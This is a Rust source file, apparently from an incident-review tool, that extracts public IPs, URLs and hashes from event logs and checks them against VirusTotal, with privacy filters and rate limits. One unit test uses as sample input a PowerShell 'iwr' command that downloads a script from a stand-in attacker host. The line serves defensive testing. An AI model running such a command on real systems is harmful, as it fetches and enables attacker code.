//! Indicator extraction and VirusTotal lookups.
//!
//! Lookups happen only when someone clicks. Only the indicator itself (an IP,
//! domain, URL or file hash) is sent, never event contents.

use crate::db::Db;
use std::collections::BTreeSet;
use std::net::IpAddr;
use std::sync::Mutex;
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

const KEY_PATH: &str = "vt.key";
const CACHE_SECS: i64 = 24 * 3600;
/// The free VirusTotal API allows four requests a minute.
const PER_MINUTE: usize = 4;
static RECENT: Mutex<Vec<Instant>> = Mutex::new(Vec::new());

#[derive(Debug, PartialEq)]
pub enum Kind {
    Ip,
    Domain,
    Url,
    Hash,
}

fn is_public_ip(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v) => {
            !(v.is_private() || v.is_loopback() || v.is_link_local() || v.is_unspecified()
                || v.is_broadcast() || v.is_multicast() || v.is_documentation())
        }
        // global unicast only (2000::/3)
        IpAddr::V6(v) => (v.segments()[0] & 0xe000) == 0x2000,
    }
}

/// Decides what an indicator is. Returns None for anything that should not be
/// sent out: private addresses, internal names, or text that is none of these.
pub fn classify(s: &str) -> Option<Kind> {
    if s.len() > 2000 || s.chars().any(|c| c.is_whitespace() || c.is_control()) {
        return None;
    }
    if let Ok(ip) = s.parse::<IpAddr>() {
        return is_public_ip(ip).then_some(Kind::Ip);
    }
    if [32, 40, 64].contains(&s.len()) && s.chars().all(|c| c.is_ascii_hexdigit()) {
        return Some(Kind::Hash);
    }
    let lower = s.to_ascii_lowercase();
    if let Some(rest) = lower.strip_prefix("http://").or_else(|| lower.strip_prefix("https://")) {
        let authority = rest.split(['/', '?', '#']).next().unwrap_or("");
        // never send a URL that carries a username or password
        if authority.contains('@') {
            return None;
        }
        let host = authority.split(':').next().unwrap_or("");
        return matches!(classify(host), Some(Kind::Ip) | Some(Kind::Domain)).then_some(Kind::Url);
    }
    let labels: Vec<&str> = lower.split('.').collect();
    let tld = labels.last().copied().unwrap_or("");
    let domain = labels.len() > 1
        && tld.len() > 1
        && tld.chars().all(|c| c.is_ascii_alphabetic())
        && !["local", "lan", "internal", "home", "arpa"].contains(&tld)
        && labels.iter().all(|l| !l.is_empty() && l.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_'));
    domain.then_some(Kind::Domain)
}

/// Pulls public IPs, URLs and file hashes out of the incident's events.
/// Bare domains are not guessed from free text: "System.Net" looks like one.
pub fn indicators(events: &[serde_json::Value]) -> Vec<String> {
    let mut found = BTreeSet::new();
    for event in events {
        let Some(fields) = event["data"].as_object() else { continue };
        for value in fields.values().filter_map(|v| v.as_str()) {
            for token in value.split(|c: char| c.is_whitespace() || "\"'`<>()[]{},;|=".contains(c)) {
                let token = token.trim_end_matches(['.', ':']);
                match classify(token) {
                    Some(Kind::Ip) | Some(Kind::Url) | Some(Kind::Hash) => {
                        found.insert(token.to_string());
                    }
                    _ => {}
                }
            }
        }
    }
    found.into_iter().take(30).collect()
}

fn base64_url(data: &[u8]) -> String {
    const A: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_";
    let mut out = String::new();
    for chunk in data.chunks(3) {
        let n = chunk.iter().enumerate().fold(0u32, |n, (i, b)| n | (*b as u32) << (16 - 8 * i));
        for i in 0..=chunk.len() {
            out.push(A[((n >> (18 - 6 * i)) & 63) as usize] as char);
        }
    }
    out
}

pub fn configured() -> bool {
    std::fs::read_to_string(KEY_PATH).map(|k| !k.trim().is_empty()).unwrap_or(false)
}

pub fn lookup(db: &Db, indicator: &str) -> serde_json::Value {
    let Some(kind) = classify(indicator) else {
        return serde_json::json!({"error": "Not a public IP, domain, URL or file hash, so nothing was sent."});
    };
    // VirusTotal identifies a URL by its unpadded base64, and so does its website.
    let (api, gui, id) = match kind {
        Kind::Ip => ("ip_addresses", "ip-address", indicator.to_string()),
        Kind::Domain => ("domains", "domain", indicator.to_string()),
        Kind::Hash => ("files", "file", indicator.to_string()),
        Kind::Url => ("urls", "url", base64_url(indicator.as_bytes())),
    };
    let link = format!("https://www.virustotal.com/gui/{}/{}", gui, id);

    let now = SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs() as i64).unwrap_or(0);
    if let Some(cached) = db.cached_lookup(indicator, now - CACHE_SECS) {
        if let Ok(v) = serde_json::from_str(&cached) {
            return v;
        }
    }
    let key = match std::fs::read_to_string(KEY_PATH) {
        Ok(k) if !k.trim().is_empty() => k.trim().to_string(),
        _ => return serde_json::json!({"link": link, "error": "No VirusTotal API key on the server yet."}),
    };
    {
        let mut recent = RECENT.lock().unwrap();
        recent.retain(|t| t.elapsed() < Duration::from_secs(60));
        if recent.len() >= PER_MINUTE {
            return serde_json::json!({"link": link, "error": "Limit of 4 lookups a minute reached. Try again shortly."});
        }
        recent.push(Instant::now());
    }

    let response = ureq::get(&format!("https://www.virustotal.com/api/v3/{}/{}", api, id))
        .set("x-apikey", &key)
        .timeout(Duration::from_secs(10))
        .call();
    let result = match response {
        Ok(r) => {
            let body: serde_json::Value = r
                .into_string()
                .ok()
                .and_then(|s| serde_json::from_str(&s).ok())
                .unwrap_or_default();
            let stats = &body["data"]["attributes"]["last_analysis_stats"];
            if !stats.is_object() {
                return serde_json::json!({"link": link, "error": "Unexpected answer from VirusTotal."});
            }
            serde_json::json!({"link": link, "stats": stats})
        }
        Err(ureq::Error::Status(404, _)) => serde_json::json!({"link": link, "unknown": true}),
        Err(ureq::Error::Status(code, _)) => {
            return serde_json::json!({"link": link, "error": format!("VirusTotal answered with error {}", code)})
        }
        Err(_) => return serde_json::json!({"link": link, "error": "Could not reach VirusTotal."}),
    };
    db.store_lookup(indicator, now, &result.to_string());
    result
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_public_indicators_are_sent() {
        for private in ["10.0.0.20", "10.0.0.1", "127.0.0.1", "::1", "fe80::1", "-", "logdrift.local",
                        "http://10.0.0.5/admin", "https://user:pass@example.com/x"] {
            assert_eq!(classify(private), None, "{}", private);
        }
        assert_eq!(classify("8.8.8.8"), Some(Kind::Ip));
        assert_eq!(classify("example.com"), Some(Kind::Domain));
        assert_eq!(classify("https://example.com/a.ps1"), Some(Kind::Url));
        assert_eq!(classify(&"a".repeat(64)), Some(Kind::Hash));
        assert_eq!(base64_url(b"http://a.co/"), "aHR0cDovL2EuY28v");
        assert_eq!(base64_url(b"ab"), "YWI");
    }

    #[test]
    fn finds_indicators_in_event_text() {
        let ev = serde_json::json!({"data": {"script": "iwr 'https://evil.example.com/p.ps1'; ping 8.8.8.8.", "src_ip": "10.0.0.9"}});
        assert_eq!(indicators(&[ev]), vec!["8.8.8.8", "https://evil.example.com/p.ps1"]);
    }
}
